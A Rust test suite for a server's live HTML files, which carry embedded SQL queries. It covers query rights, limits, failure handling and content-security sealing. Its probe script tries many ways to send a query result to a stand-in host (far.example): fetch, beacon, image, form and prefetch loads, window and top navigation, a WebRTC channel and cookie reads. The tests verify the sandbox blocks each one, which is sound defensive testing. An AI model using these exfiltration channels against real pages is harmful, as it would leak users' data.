//! HTML files with live figures, over HTTP and in a browser: whose rights
//! read the figures, what they may cost, what a failure leaves, and that a
//! file given figures can send them nowhere.

use std::io::{BufRead, BufReader, Write};

use super::files::{browser_tools, call, thread, topics_count, uploaded};
use super::passkey::enrolled_with;
use super::threads::post;
use super::*;
use crate::store::PostKind;
use crate::store::testing::execute;

const ROLE: &str = "flywheel";

/// An HTML file that names `queries`, with `rest` after them.
fn html(queries: &Value, rest: &str) -> String {
    format!(
        "<!doctype html><title>t</title>\
         <script type=\"application/json\" id=\"yard-queries\">{queries}</script>{rest}"
    )
}

/// `html` as a file on a post by [`ROLE`].
fn posted(world: &World, html: &str) -> i64 {
    let limits = world.live.get().file_limits();
    let file = world
        .store
        .add_file("page.html", html.as_bytes(), ROLE, &limits)
        .unwrap();
    let look = post(ROLE, "owner", PostKind::Post, None, "Look.");
    let post = world.store.new_post(&look).unwrap().id;
    world.store.attach_files(post, &[file.id], ROLE).unwrap();
    file.id
}

/// The file's figures once no fill of them runs.
fn settled(world: &World, id: i64) -> Value {
    for _ in 0..3000 {
        let answer = owner_get(world, &format!("/api/files/{id}/figures"));
        assert_eq!(status(&answer), "200", "{answer}");
        let figures: Value = serde_json::from_str(body(&answer)).unwrap();
        if figures["filling"] == false {
            return figures;
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    panic!("file {id} is still filling");
}

fn fills(world: &World) -> u64 {
    world.shared.pages.fills_started()
}

fn header<'a>(answer: &'a str, name: &str) -> Option<&'a str> {
    let head = answer.split("\r\n\r\n").next().unwrap();
    head.lines()
        .filter_map(|line| line.split_once(": "))
        .find(|(key, _)| key.eq_ignore_ascii_case(name))
        .map(|(_, value)| value)
}

/// Harm: a page shows its reader what its role may not read, or a file
/// nobody answers for runs queries.
#[test]
fn a_files_queries_have_the_rights_of_the_role_that_added_it() {
    let (world, phone) = enrolled_with("live-files-rights", false);
    execute(
        &world.store,
        "INSERT INTO journal (role, text, at) VALUES
         ('flywheel', 'my own', 1), ('surveyor', 'not mine', 1)",
        [],
    );
    let page = html(
        &json!({
            "own": "SELECT text FROM journal_own",
            "all": "SELECT text FROM journal",
            "tokens": "SELECT count(*) FROM tokens",
        }),
        "",
    );
    let figures = settled(&world, posted(&world, &page));
    assert_eq!(figures["role"], ROLE);
    let queries = &figures["results"]["queries"];
    assert_eq!(queries["own"]["columns"], json!(["text"]));
    assert_eq!(queries["own"]["rows"], json!([["my own"]]));
    for name in ["all", "tokens"] {
        assert!(queries[name]["error"].is_string(), "{figures}");
        assert_eq!(queries[name]["rows"], Value::Null, "{figures}");
    }
    assert_eq!(fills(&world), 1);

    let owners = uploaded(&world, &phone.session, "page.html", page.as_bytes());
    let figures = settled(&world, owners);
    assert_eq!(figures["role_configured"], false);
    assert_eq!(figures["results"], Value::Null);
    assert_eq!(fills(&world), 1, "the owner's own file ran a query");
}

/// Harm: an open page costs yardd more than a live page may, or runs on
/// with pages off.
#[test]
fn a_files_queries_are_held_to_a_live_pages_limits_and_setting() {
    let (world, _phone) = enrolled_with("live-files-limits", false);
    let rows = |n: i64| {
        format!(
            "WITH RECURSIVE c(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM c WHERE n < {n}) SELECT n FROM c"
        )
    };
    let id = posted(
        &world,
        &html(&json!({ "most": rows(500), "over": rows(501) }), ""),
    );
    let figures = settled(&world, id);
    let queries = &figures["results"]["queries"];
    let most = queries["most"]["rows"].as_array();
    assert_eq!(most.map(Vec::len), Some(500), "{figures}");
    assert!(queries["over"]["error"].is_string(), "{figures}");

    world.clock.advance(Duration::from_secs(59));
    assert_eq!(settled(&world, id)["refresh_secs"], 1);
    assert_eq!(fills(&world), 1, "one fill a minute");

    let eleven: serde_json::Map<String, Value> = (0..11)
        .map(|n| (format!("q{n}"), json!("SELECT 1")))
        .collect();
    for refused in [
        html(&json!(eleven), ""),
        html(&json!({ "write": "DELETE FROM tickets" }), ""),
        "<script id=\"yard-queries\">{</script>".to_string(),
    ] {
        let figures = settled(&world, posted(&world, &refused));
        assert!(figures["failure"].is_string(), "{figures}");
        assert_eq!(figures["results"], Value::Null);
    }
    assert_eq!(fills(&world), 1, "a refused declaration ran");

    let mut config = (*world.live.get()).clone();
    config.console.as_mut().unwrap().pages = false;
    world.live.replace(config, world.live.file());
    world.clock.advance(Duration::from_secs(60));
    let off = owner_get(&world, &format!("/api/files/{id}/figures"));
    assert_eq!(status(&off), "404", "{off}");
    assert_eq!(fills(&world), 1, "a query ran with pages off");
}

/// Harm: a failed query blanks the page, or old figures pass for new.
#[test]
fn a_failed_query_keeps_its_last_figures_their_time_and_the_failure() {
    let world = world("live-files-failed", Duration::from_secs(5));
    // It fails once the role has a journal entry: abs() of the least integer overflows.
    let fails = "SELECT CASE WHEN count(*) = 0 THEN 7 ELSE abs(-9223372036854775807 - 1) END AS n FROM journal_own";
    let id = posted(
        &world,
        &html(
            &json!({ "count": "SELECT count(*) AS n FROM journal_own", "fails": fails }),
            "",
        ),
    );
    let first = settled(&world, id);
    assert_eq!(
        first["results"]["queries"]["fails"],
        json!({ "columns": ["n"], "rows": [[7]], "figures_at": 1_000_000 })
    );

    execute(
        &world.store,
        "INSERT INTO journal (role, text, at) VALUES ('flywheel', 'x', 1)",
        [],
    );
    // Twice: the time stays that of the figures, not of the last failure.
    for minute in 1..3 {
        world.clock.advance(Duration::from_secs(60));
        owner_get(&world, &format!("/api/files/{id}/figures"));
        let results = settled(&world, id)["results"].take();
        assert_eq!(results["filled_at"], 1_000_000 + minute * 60_000);
        assert_eq!(results["queries"]["count"]["rows"], json!([[1]]));
        let failed = &results["queries"]["fails"];
        assert_eq!(failed["rows"], json!([[7]]));
        assert_eq!(failed["figures_at"], 1_000_000);
        assert!(failed["error"].is_string(), "{results}");
    }

    execute(&world.store, "DELETE FROM journal", []);
    world.clock.advance(Duration::from_secs(60));
    owner_get(&world, &format!("/api/files/{id}/figures"));
    let results = settled(&world, id)["results"].take();
    assert_eq!(
        results["queries"]["fails"],
        json!({ "columns": ["n"], "rows": [[7]], "figures_at": 1_180_000 })
    );
}

/// Harm: a file given figures is served with the policy that lets it load
/// from the listed hosts, or every other HTML file loses that policy.
#[test]
fn a_file_that_names_queries_is_sealed_and_any_other_is_served_as_before() {
    let (world, phone) = enrolled_with("live-files-policy", false);
    let framed = "Sec-Fetch-Dest: iframe\r\nSec-Fetch-Site: same-origin\r\n";
    let get = |path: String| {
        let (head, body) = call(&world, Some(&phone.session), "GET", &path, framed, b"");
        assert_eq!(status(&head), "200", "{head}");
        format!("{head}\r\n\r\n{}", String::from_utf8(body).unwrap())
    };

    let live = posted(&world, &html(&json!({ "n": "SELECT 1" }), ""));
    // No block the reader accepts, and still sealed: a browser may read it otherwise.
    let odd = posted(&world, "<!-- YARD-queries --><p>x");
    for id in [live, odd] {
        let file = get(format!("/api/files/{id}"));
        assert_eq!(
            header(&file, "Content-Security-Policy"),
            Some(
                "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; \
                 style-src 'unsafe-inline'; img-src data:; font-src data:; base-uri 'none'; \
                 form-action 'none'"
            )
        );
        assert_eq!(header(&file, "Connection-Allowlist"), Some("()"));
        assert_eq!(header(&file, "Cache-Control"), Some("no-store"));
        let viewer = get(format!("/files/{id}"));
        assert_eq!(
            header(&viewer, "Content-Security-Policy").unwrap(),
            format!(
                "default-src 'none'; script-src 'self'; connect-src 'self'; \
                 style-src 'unsafe-inline'; frame-src {0}/live_probe {0}/api/files/{id}",
                world.addr
            )
        );
        assert!(viewer.contains("sandbox=\"allow-scripts\""), "{viewer}");
    }

    let probe = get("/live_probe".into());
    assert_eq!(header(&probe, "Connection-Allowlist"), Some("()"));

    let plain = posted(&world, "<p>x");
    let file = get(format!("/api/files/{plain}"));
    let policy = header(&file, "Content-Security-Policy").unwrap();
    assert!(policy.contains("https://cdnjs.cloudflare.com"), "{policy}");
    assert_eq!(header(&file, "Connection-Allowlist"), None);
    assert!(!get(format!("/files/{plain}")).contains("live_file.js"));
    let figures = owner_get(&world, &format!("/api/files/{plain}/figures"));
    assert_eq!(status(&figures), "404", "{figures}");
}

/// What a file does with the figures it is handed: it logs that it is
/// shown, then logs them, tries
/// each way out that leaves it in its frame, then `leave`.
fn probe(stun: &str, leave: &str) -> String {
    let script = r#"<body><script>
const log = text => console.log("probe", text), far = "http://far.example/", listed = "https://cdnjs.cloudflare.com/";
const add = (tag, set) => document.body.append(Object.assign(document.createElement(tag), set));
let begun = false;
log("shown");
addEventListener("message", async event => {
  if (begun || event.data.type !== "yard-figures") return;
  begun = true;
  const n = event.data.queries.secret.rows[0][0];
  log("handed " + n);
  for (const [name, url, options] of [
    ["far", far + "fetch?" + n, { mode: "no-cors", method: "POST", body: String(n) }],
    ["listed", listed + "fetch?" + n, { mode: "no-cors" }],
    ["read", "/api/topics", { credentials: "include" }],
    ["write", "/api/topics", { mode: "no-cors", credentials: "include", method: "POST", body: '{"text":"mine","to":"surveyor"}' }],
  ]) await fetch(url, options).then(() => log(name + " went"), () => log(name + " refused"));
  try { log("cookie " + document.cookie); } catch (e) { log("cookie refused"); }
  try { navigator.sendBeacon(far + "beacon", String(n)); } catch (e) {}
  for (const host of [far, listed]) {
    add("img", { src: host + "image?" + n });
    add("script", { src: host + "script?" + n });
    add("iframe", { src: host + "frame?" + n });
    for (const rel of ["stylesheet", "prefetch", "prerender", "preconnect", "dns-prefetch"]) add("link", { rel, href: host + rel + "?" + n });
    add("form", { action: host + "form", method: "post", innerHTML: `<input name="n" value="${n}">` });
    document.forms[document.forms.length - 1].submit();
  }
  try { log(open(far + "window?" + n) ? "window went" : "window refused"); } catch (e) { log("window refused"); }
  try { top.location = far + "top?" + n; } catch (e) {}
  // WebRTC is under no content policy: its packets are the way out the connection list closes.
  const call = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:STUN" }] });
  call.createDataChannel(String(n));
  await call.setLocalDescription(await call.createOffer());
  for (let i = 0; i < 20 && call.iceGatheringState !== "complete"; i++) await new Promise(r => setTimeout(r, 50));
  log("done");
  LEAVE
});
</script>"#;
    let script = script.replace("STUN", stun).replace("LEAVE", leave);
    html(&json!({ "secret": "SELECT 41 + 1 AS n" }), &script)
}

/// Harm: a page a role wrote sends the owner's figures to someone else.
/// Browsers are found, skipped and required as for
/// `an_html_file_runs_in_the_viewer_and_reaches_nothing`.
#[test]
fn a_page_given_figures_can_send_them_nowhere() {
    let name = "a_page_given_figures_can_send_them_nowhere";
    let required = crate::testing::opt_in("YARD_REQUIRE_BROWSERS").is_some_and(|v| v == "1");
    let (browsers, node) = browser_tools();
    for (browser, chrome) in browsers {
        match (chrome, &node) {
            (Ok(chrome), Ok(node)) => {
                sends_nothing_in(browser, &chrome, node);
                is_handed_nothing_unsealed(browser, &chrome, node);
            }
            (chrome, node) => {
                let missing = [chrome.err(), node.clone().err()];
                assert!(!required, "{name} needs {browser} and node: {missing:?}");
                // Straight to stderr: a passing test's `eprintln!` is dropped.
                let _ = writeln!(std::io::stderr(), "{name}: {browser} skipped: {missing:?}");
            }
        }
    }
}

/// A transient Chrome startup failure must not stop the security check.
#[cfg(unix)]
#[test]
fn live_figures_check_retries_a_chrome_that_never_wrote_its_port() {
    use std::os::unix::fs::PermissionsExt;

    let (browsers, node) = browser_tools();
    let Some(chrome) = browsers.into_iter().find_map(|(_, chrome)| chrome.ok()) else {
        return;
    };
    let Ok(node) = node else { return };
    let (world, _) = enrolled_with("live-files-retry", false);
    let wrapper = world.dir.join("chrome-retry");
    let marker = world.dir.join("chrome-started");
    let quote = |path: &Path| format!("'{}'", path.display().to_string().replace('\'', "'\\''"));
    std::fs::write(
        &wrapper,
        format!(
            "#!/bin/sh\nif [ ! -e {} ]; then touch {}; exec /bin/sleep 60; fi\nexec {} \"$@\"\n",
            quote(&marker),
            quote(&marker),
            quote(&chrome)
        ),
    )
    .unwrap();
    std::fs::set_permissions(&wrapper, std::fs::Permissions::from_mode(0o755)).unwrap();
    sends_nothing_in("retry", &wrapper, &node);
}

fn sends_nothing_in(browser: &str, chrome: &Path, node: &Path) {
    let (world, phone) = enrolled_with(&format!("live-files-{browser}"), false);
    // A file here that may load from a listed host: the frame must not become it.
    let other = uploaded(
        &world,
        &phone.session,
        "other.html",
        b"<script src=\"https://cdnjs.cloudflare.com/other.js\"></script>",
    );
    thread(&world, &phone.session, &[other]);

    let ways = [
        "",
        "location.href = far + 'self?' + n;",
        "add('a', { href: far + 'link?' + n }); document.querySelector('a').click();",
        "document.head.append(Object.assign(document.createElement('meta'), { httpEquiv: 'refresh', content: '0;url=' + far + 'meta?' + n }));",
        &format!("location.href = '/api/files/{other}#' + n;"),
    ];
    let before = std::cell::Cell::new(0);
    let seen = opened_in(&world, &phone.session, chrome, node, &[], |stun| {
        let files = ways.iter().map(|leave| {
            let id = posted(&world, &probe(stun, leave));
            format!("{id}:{}", if leave.is_empty() { "stay" } else { "leave" })
        });
        let files = files.collect::<Vec<_>>().join(",");
        before.set(topics_count(&world));
        files
    });

    for logged in seen["files"].as_array().unwrap() {
        assert_eq!(
            *logged,
            json!([
                "shown",
                "handed 42",
                "far refused",
                "listed refused",
                "read refused",
                "write refused",
                "cookie refused",
                "window refused",
                "done"
            ]),
            "{browser}: {seen}"
        );
    }
    assert_eq!(seen["files"].as_array().unwrap().len(), ways.len());
    let said = seen["said"][0].as_str().unwrap();
    assert!(said.starts_with("flywheel's figures from "), "{said}");
    assert_eq!(seen["outside"], json!([]), "{browser}: a figure got out");
    assert_eq!(
        topics_count(&world),
        before.get(),
        "{browser}: it wrote a post"
    );
}

/// A browser that does not follow `Connection-Allowlist`, as Safari and
/// Firefox may not: the file is shown, and is given no figures.
fn is_handed_nothing_unsealed(browser: &str, chrome: &Path, node: &Path) {
    let (world, phone) = enrolled_with(&format!("live-files-unsealed-{browser}"), false);
    let flags = ["--disable-features=ConnectionAllowlists"];
    let seen = opened_in(&world, &phone.session, chrome, node, &flags, |stun| {
        format!("{}:unsealed", posted(&world, &probe(stun, "")))
    });
    assert_eq!(seen["files"], json!([["shown"]]), "{browser}: {seen}");
    assert_eq!(
        seen["said"][0],
        "No live figures: this browser would let the file send them out, by a request, \
         a prefetch, a call. A current Chrome does not."
    );
    assert_eq!(seen["outside"], json!([]), "{browser}");
    assert_eq!(fills(&world), 0, "{browser}: a query ran for no reader");
}

/// What `live_files_browser.js` saw of the files `files` makes, given the
/// port of its STUN server, in a browser started with `flags`.
fn opened_in(
    world: &World,
    session: &str,
    chrome: &Path,
    node: &Path,
    flags: &[&str],
    files: impl Fn(&str) -> String,
) -> Value {
    let work = world.dir.join("browser");
    std::fs::create_dir_all(&work).unwrap();
    let script = work.join("live_files_browser.js");
    std::fs::write(&script, include_str!("live_files_browser.js")).unwrap();
    std::fs::write(
        work.join("chrome_start.js"),
        include_str!("../../../../console/chrome_start.js"),
    )
    .unwrap();
    std::fs::write(
        work.join("ready_file.js"),
        include_str!("../../../../console/ready_file.js"),
    )
    .unwrap();
    let mut child = crate::testing::command(node)
        .arg(&script)
        .arg(chrome)
        .args([&format!("http://{}", world.addr), session])
        .arg(&work)
        .args(flags)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut out = BufReader::new(child.stdout.take().unwrap());
    let mut stun = String::new();
    out.read_line(&mut stun).unwrap();
    let mut stdin = child.stdin.take().unwrap();
    stdin.write_all(files(stun.trim()).as_bytes()).unwrap();
    drop(stdin);
    let mut line = String::new();
    out.read_line(&mut line).unwrap();
    assert!(child.wait().unwrap().success(), "{line}");
    serde_json::from_str(&line).unwrap()
}
